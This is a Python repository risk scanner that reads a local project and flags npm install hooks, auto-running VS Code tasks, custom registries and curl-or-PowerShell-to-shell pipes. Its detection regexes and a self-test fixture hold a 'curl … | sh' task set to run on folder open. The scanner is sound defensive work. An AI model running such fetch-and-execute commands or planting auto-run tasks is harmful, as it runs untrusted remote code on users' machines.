"""Read a local project for warning signs before trusting or running it."""

import argparse
import json
import os
import re
import stat
import tempfile
from pathlib import Path

__version__ = "0.2.0"

MAX_BYTES = 2 * 1024 * 1024
SKIP_DIRS = {".git", "node_modules", ".venv", "__pycache__"}
SOURCE_EXTS = {
    ".js",
    ".jsx",
    ".mjs",
    ".cjs",
    ".ts",
    ".tsx",
    ".mts",
    ".cts",
    ".py",
    ".sh",
    ".bash",
    ".zsh",
    ".ps1",
    ".cmd",
    ".bat",
}
JSONC_TOKENS = re.compile(r'"(?:\\.|[^"\\])*"|//[^\r\n]*|/\*[\s\S]*?\*/|,\s*(?=[}\]])')
REMOTE_PIPE = re.compile(
    r"\b(?:curl|wget)(?:\.exe)?\b[^\r\n|]*\|\s*"
    r"(?:&\s*)?(?:[\w./\\:-]+[/\\])?"
    r"(?:bash|zsh|sh|cmd|pwsh|powershell)(?:\.exe)?\b",
    re.I,
)
POWERSHELL_REMOTE = re.compile(
    r"\b(?:invoke-webrequest|invoke-restmethod|iwr|irm)\b[^\r\n]*"
    r"\|\s*(?:invoke-expression|iex)\b",
    re.I,
)
NPM_HOOK = re.compile(
    r"preinstall|install|postinstall|prepare|prepublish|preprepare|postprepare"
)
NPM_ENTRY = re.compile(r"(?:pre|post)?(?:start|dev|build|serve)")
SECRETS = re.compile(
    r"\b(?:process\.env\b|os\.environ\b|load_dotenv\s*\(|dotenv\s*\.|"
    r"readFile(?:Sync)?\s*\([^\n]*[\x22\x27]\.env\b)",
    re.I,
)
NETWORK = re.compile(
    r"\b(?:fetch\s*\(|axios\b|https?\.request\s*\(|requests\.(?:post|get)\s*\(|"
    r"urllib\.request\b|invoke-(?:webrequest|restmethod)\b)|\bhttps?://",
    re.I,
)
EXECUTION = re.compile(
    r"\b(?:child_process|subprocess\b|os\.system\s*\(|"
    r"eval\s*\(|new\s+Function\s*\(|vm\.runIn\w+\s*\(|"
    r"invoke-expression\b)",
    re.I,
)


def read_text(path):
    # Read only regular files. Nonblocking and no-follow flags also protect the POSIX open.
    before = path.lstat()
    if not stat.S_ISREG(before.st_mode) or is_reparse_point(before):
        raise ValueError("link, reparse point, or special file")
    if before.st_size > MAX_BYTES:
        raise ValueError("file exceeds the 2 MiB scan limit")
    flags = os.O_RDONLY | getattr(os, "O_BINARY", 0)
    flags |= getattr(os, "O_NOFOLLOW", 0) | getattr(os, "O_NONBLOCK", 0)
    with os.fdopen(os.open(path, flags), "rb") as stream:
        after = os.fstat(stream.fileno())
        if not stat.S_ISREG(after.st_mode) or not os.path.samestat(before, after):
            raise ValueError("file changed before it could be read")
        data = stream.read(MAX_BYTES + 1)
    if len(data) > MAX_BYTES:
        raise ValueError("file exceeds the 2 MiB scan limit")
    if data.startswith((b"\xff\xfe", b"\xfe\xff")):
        return data.decode("utf-16")
    return data.decode("utf-8-sig")


def parse_config(source, allow_comments=False):
    if allow_comments:
        source = JSONC_TOKENS.sub(
            lambda match: match[0] if match[0].startswith('"') else " ", source
        )
        # Comments can sit between a trailing comma and its closing bracket.
        source = JSONC_TOKENS.sub(
            lambda match: match[0] if match[0].startswith('"') else " ", source
        )
    data = json.loads(source)
    if not isinstance(data, dict):
        raise ValueError("expected an object at the top level")
    return data


def inspect_file(path, source):
    if path.name == "package.json":
        scripts = parse_config(source).get("scripts", {})
        if not isinstance(scripts, dict):
            raise ValueError("expected a scripts object")
        for name, script in scripts.items():
            if not isinstance(script, str):
                yield (
                    "REVIEW",
                    f"Script {name!r} could not be checked because it is not text.",
                )
                continue
            if REMOTE_PIPE.search(script) or POWERSHELL_REMOTE.search(script):
                yield (
                    "HIGH",
                    f"Script {name!r} passes downloaded content directly to a shell.",
                )
            elif NPM_HOOK.fullmatch(name):
                yield (
                    "REVIEW",
                    f"npm hook {name!r} can run automatically. Inspect its command.",
                )
            elif NPM_ENTRY.fullmatch(name):
                yield (
                    "REVIEW",
                    f"npm script {name!r} can run during startup or a build. Inspect its command.",
                )
        return

    if path.name == "tasks.json" or path.suffix == ".code-workspace":
        data = parse_config(source, allow_comments=True)
        if path.suffix == ".code-workspace":
            data = data.get("tasks", {})
        if not isinstance(data, dict) or not isinstance(data.get("tasks", []), list):
            raise ValueError("expected a task configuration")
        for index, task in enumerate(data.get("tasks", []), 1):
            if not isinstance(task, dict):
                yield "REVIEW", f"Task #{index} is malformed and could not be checked."
                continue
            run_options = task.get("runOptions", {})
            if not isinstance(run_options, dict):
                yield "REVIEW", f"Task #{index} has malformed run options."
            elif run_options.get("runOn") == "folderOpen":
                yield (
                    "REVIEW",
                    f"Task #{index} can run on folder open when automatic tasks are allowed.",
                )
            # Joining string values also catches commands split across command and args.
            for config in (
                task,
                task.get("windows"),
                task.get("linux"),
                task.get("osx"),
            ):
                if not isinstance(config, dict):
                    continue
                args = config.get("args", [])
                if not isinstance(args, list):
                    yield "REVIEW", f"Task #{index} has malformed arguments."
                    args = []
                command = " ".join(
                    str(part) for part in [config.get("command", ""), *args]
                )
                if REMOTE_PIPE.search(command) or POWERSHELL_REMOTE.search(command):
                    yield (
                        "HIGH",
                        f"Task #{index} passes downloaded content directly to a shell.",
                    )
                    break
        return

    if path.name == ".npmrc":
        if re.search(r"^\s*(?:@[^\s:]+:)?registry\s*=", source, re.M | re.I):
            yield (
                "REVIEW",
                "Project sets a package registry. Confirm you recognize and trust it.",
            )
        return

    match = REMOTE_PIPE.search(source) or POWERSHELL_REMOTE.search(source)
    if match:
        line = source.count("\n", 0, match.start()) + 1
        yield (
            "HIGH",
            f"Line {line} appears to pass downloaded content directly to a shell.",
        )
    if SECRETS.search(source) and NETWORK.search(source) and EXECUTION.search(source):
        yield (
            "REVIEW",
            "One file mentions environment secrets, networking, and code execution. Check whether they are connected.",
        )


def is_link(path):
    info = path.lstat()
    return stat.S_ISLNK(info.st_mode) or is_reparse_point(info)


def is_reparse_point(info):
    return bool(
        getattr(info, "st_file_attributes", 0) & stat.FILE_ATTRIBUTE_REPARSE_POINT
    )


def scan(root):
    scanned = skipped = excluded = 0
    counts = {"HIGH": 0, "REVIEW": 0}

    def walk_error(error):
        nonlocal skipped
        skipped += 1
        print(f"SKIPPED  {ascii(error.filename)}  Cannot list directory.")

    # Callers should use a stable local copy. Traversal assumes directories stay put.
    for folder, dirs, files in os.walk(root, onerror=walk_error, followlinks=False):
        for name in sorted(dirs):
            path = Path(folder, name)
            if name in SKIP_DIRS:
                dirs.remove(name)
                excluded += 1
                continue
            try:
                if not is_link(path):
                    continue
            except OSError:
                pass
            dirs.remove(name)
            skipped += 1
            print(
                f"SKIPPED  {ascii(str(path.relative_to(root)))}  Linked or unreadable directory."
            )
        dirs.sort()

        for name in sorted(files):
            path = Path(folder, name)
            if not (
                name in {"package.json", ".npmrc"}
                or (name == "tasks.json" and path.parent.name == ".vscode")
                or path.suffix.lower() in SOURCE_EXTS | {".code-workspace"}
            ):
                continue
            label = ascii(path.relative_to(root).as_posix())
            try:
                findings = list(inspect_file(path, read_text(path)))
            except (OSError, ValueError, RecursionError) as error:
                skipped += 1
                print(
                    f"SKIPPED  {label}  {type(error).__name__}. File could not be inspected."
                )
                continue
            scanned += 1
            for level, message in findings:
                counts[level] += 1
                print(f"{level:7}  {label}  {ascii(message)[1:-1]}")

    print(
        f"\n{scanned} files scanned | {skipped} skipped | {excluded} dependency or metadata directories excluded"
    )
    print(f"{counts['HIGH']} high | {counts['REVIEW']} review")
    if counts["HIGH"]:
        print(
            "STOP. Review the high findings before installing or running this project."
        )
        return 2
    if skipped or counts["REVIEW"] or not scanned:
        print(
            "REVIEW FIRST. Check the findings, skipped files, or missing coverage before deciding."
        )
        return 1
    print(
        "NO MATCHES. The scanned files matched none of these rules. Safety is unverified."
    )
    return 0


def self_test():
    from contextlib import redirect_stdout
    from io import StringIO

    with (
        tempfile.TemporaryDirectory() as directory,
        redirect_stdout(StringIO()) as output,
    ):
        root = Path(directory)
        manifest = root / "package.json"
        manifest.write_text('{"name":"demo"}', encoding="utf-8")
        assert scan(root) == 0
        manifest.write_text('{"scripts":{"prepare":"echo test"}}', encoding="utf-8")
        assert scan(root) == 1
        editor = root / ".vscode"
        editor.mkdir()
        (editor / "tasks.json").write_text(
            '{"tasks":[null,{"runOptions":{"runOn":"folderOpen", // comment\n},'
            '"command":"curl","args":["https://example.invalid", "|", "sh"]}]}',
            encoding="utf-8",
        )
        assert scan(root) == 2 and "Task #1 is malformed" in output.getvalue()
        (root / "app.js").write_text(
            "// Text-only fixture: process.env, fetch(), child_process",
            encoding="utf-8",
        )
        assert scan(root) == 2 and "environment secrets" in output.getvalue()
        manifest.write_text("{ invalid", encoding="utf-8")
        assert scan(root) == 2 and "SKIPPED" in output.getvalue()
    print("Self-test passed.")


def main():
    parser = argparse.ArgumentParser(
        prog="repo-risk-scanner",
        description=(
            "Scan a local project offline for risky setup, editor automation, "
            "and selected suspicious source patterns."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            '  repo-risk-scanner "/path/to/project"\n'
            "  repo-risk-scanner --self-test\n\n"
            "Exit codes:\n"
            "  0  No rule matched, or the self-test passed.\n"
            "  1  Review findings, skipped files, or missing coverage.\n"
            "  2  A high finding or invalid command-line arguments.\n\n"
            "A clean scan leaves install safety unverified."
        ),
    )
    parser.add_argument(
        "--version", action="version", version=f"%(prog)s {__version__}"
    )
    parser.add_argument(
        "folder", type=Path, nargs="?", help="local project folder to read"
    )
    parser.add_argument(
        "--self-test",
        action="store_true",
        help="check the rules with inert fixture text",
    )
    args = parser.parse_args()
    if args.self_test:
        self_test()
        return 0
    if args.folder is None or not args.folder.is_dir():
        parser.error("supply a local project folder")
    return scan(args.folder.resolve())


if __name__ == "__main__":
    raise SystemExit(main())
